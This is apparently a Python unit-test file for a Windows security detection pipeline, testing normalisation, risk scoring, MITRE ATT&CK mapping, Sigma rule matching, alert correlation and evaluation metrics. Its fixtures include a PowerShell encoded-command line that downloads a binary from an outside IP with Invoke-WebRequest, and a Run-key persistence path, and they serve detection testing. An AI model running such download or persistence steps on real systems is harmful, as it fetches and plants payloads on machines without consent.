import unittest
from datetime import datetime, timezone

from app.correlation.engine import correlate_events
from app.detection.engine import DetectionEngine
from app.detection.scoring import calculate_risk, classify_risk
from app.ingestion.normalizer import normalize_record
from app.mitre.mapper import map_event_to_mitre
from app.detection.sigma_adapter import load_rules, match_rules
from app.mitre.stix_loader import load_enterprise_catalog
from app.research.evaluate import evaluate, metrics
from app.main import app, health


class PipelineTests(unittest.TestCase):
    def test_health_endpoint_contract(self):
        self.assertEqual(health()["status"], "ok")
        self.assertIn("/api/health", {route.path for route in app.routes})

    def test_normalization_and_detection(self):
        event = normalize_record({
            "Id": 4104,
            "TimeCreated": "2026-01-01T10:00:00Z",
            "ProviderName": "PowerShell",
            "ScriptBlockText": "powershell -EncodedCommand Invoke-WebRequest https://203.0.113.50/a.bin",
        })
        result = DetectionEngine().analyze({**event, "raw_data": event["raw_data"]})
        self.assertEqual(event["timestamp"].tzinfo, timezone.utc)
        self.assertGreaterEqual(result["risk_score"], 45)
        self.assertIn("T1105", result["mitre_techniques"])

    def test_scoring_and_mapping(self):
        self.assertEqual(calculate_risk(100, 100), 100)
        self.assertEqual(classify_risk(90), ("CRITICAL", "Malicious"))
        mapped = map_event_to_mitre({"process_name": "powershell.exe", "registry_path": r"HKCU\CurrentVersion\Run"})
        self.assertEqual({x["id"] for x in mapped}, {"T1059.001", "T1547.001"})

    def test_correlation_groups_related_alerts(self):
        events = [{"id": i, "timestamp": datetime(2026, 1, 1, 10, 0, i, tzinfo=timezone.utc).isoformat(), "computer": "WIN-1"} for i in range(1, 4)]
        alerts = [{"event_id": i, "risk_score": 80, "title": "PowerShell activity detected"} for i in range(1, 4)]
        groups = correlate_events(events, alerts)
        self.assertEqual(len(groups), 1)
        self.assertEqual(groups[0]["event_db_ids"], [1, 2, 3])

    def test_sigma_rules_match_and_validate(self):
        self.assertGreaterEqual(len(load_rules()), 3)
        hits = match_rules({"process_name": "powershell.exe", "command_line": "-EncodedCommand abc"})
        self.assertEqual(hits[0]["id"], "11111111-1111-4111-8111-111111111111")
        self.assertEqual(match_rules({"process_name": "notepad.exe", "command_line": "hello"}), [])

    def test_entity_correlation_keeps_related_unalerted_event(self):
        events = [
            {"id": 1, "timestamp": "2026-01-01T10:00:00+00:00", "computer": "WIN-1", "process_id": "7", "logon_id": "1"},
            {"id": 2, "timestamp": "2026-01-01T10:01:00+00:00", "computer": "WIN-1", "process_id": "7", "logon_id": "1"},
        ]
        groups = correlate_events(events, [{"event_id": 1, "risk_score": 80, "title": "PowerShell activity detected"}])
        self.assertEqual(groups[0]["event_db_ids"], [1, 2])

    def test_evaluation_is_reproducible_and_reports_metrics(self):
        records = [
            {"label": "benign", "process_name": "notepad.exe", "command_line": "open file"},
            {"label": "benign", "process_name": "svchost.exe", "command_line": "service"},
            {"label": "malicious", "process_name": "powershell.exe", "command_line": "-EncodedCommand abc"},
            {"label": "malicious", "process_name": "powershell.exe", "command_line": "Invoke-WebRequest x"},
        ]
        first = evaluate(records, seed=11)
        self.assertEqual(first, evaluate(records, seed=11))
        self.assertIn("f1", first["metrics"]["hybrid"])

    def test_metrics_counts_false_positives(self):
        result = metrics(["benign", "malicious"], ["malicious", "benign"])
        self.assertEqual((result["fp"], result["fn"]), (1, 1))

    def test_stix_loader_reads_selected_attack_patterns(self):
        import tempfile
        from pathlib import Path
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "attack.json"
            path.write_text('{"x_mitre_version":"15.1","objects":[{"type":"attack-pattern","name":"PowerShell","description":"d","external_references":[{"source_name":"mitre-attack","external_id":"T1059.001"}]}]}')
            version, catalog = load_enterprise_catalog(path)
        self.assertEqual(version, "15.1")
        self.assertEqual(catalog["T1059.001"]["name"], "PowerShell")


if __name__ == "__main__":
    unittest.main()
